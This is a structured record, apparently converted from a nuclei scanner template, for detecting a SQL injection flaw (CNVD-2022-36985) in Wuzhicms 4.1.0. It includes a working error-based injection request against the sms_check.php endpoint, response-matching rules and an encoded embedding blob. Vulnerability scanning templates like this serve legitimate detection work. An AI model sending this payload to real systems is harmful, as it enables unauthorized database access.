# Slot: ae6adc72d2c4fa0b
## Domain
security/nuclei/critical

## Invariant
Wuzhicms 4.1.0 - SQL Injection

## Context
tags: cnvd, cnvd2022, wuzhicms, sqli, vuln
cwe: CWE-89
provenance: nuclei-templates/http/cnvd/2022/CNVD-2022-36985.yaml

## Actions
- mimic:http_request method=GET paths=['{{BaseURL}}/api/sms_check.php?param=1%27%20and%20updatexml(1,concat(0x7e,(SELECT%20md5({{num}})),0x7e),1)--%20']

## Gate
- word part=body values=['c8c605999f3d8352d7bb792cf3fdb25'] cond=or
- status part=body values=[200] cond=or

## Embedding
4Ovx+hX+BP3y8ggAEwQFAPkDAPf+9gbs6hEI6AHFAfjq9vr4+e8DBh0L+AYB8vkLBBEQCvkUDPIXAP8JAw/WFfQJB+0GEgHx9iIB+AT2Cf75Eu/xAgjyEwDwA/UPAPIEEf34f+7/3P0IA+7j+f0H7xvx+OwZCPD9AfwLCQv/9w/8DAoD6gIC/wbqEPHv9/zy7RfqA/P9/yj1EuoYDRD0BvXs8jgF5v8cFQP1//QAA/H4+wYTBQUIDPr97/0S8fP+8AL99QQIBOMjB/YE9fMC6/v7Ag37CvEN+gYMAvMN6o4I7u3k9AH/CBkIH/fc/wUX/O4BAv0F8gQDMgwC8BcB/ugPBO4S+gQF9AriGwTxAQ4RABrrFwMC5wQUDATvCPT79wb2J/jlH/0BEgLu9/gM/v0SBAAQDg8cAwX56PMY/p0JExf38BL14eUICuwGCAQG7wf9/RM5MAMF/A79FOwJEg4UGgAU9//eGegNBQAE+wYMBwsP/QsHBvL5/QT8CAzh

## Metadata
- source: marked
- severity: critical
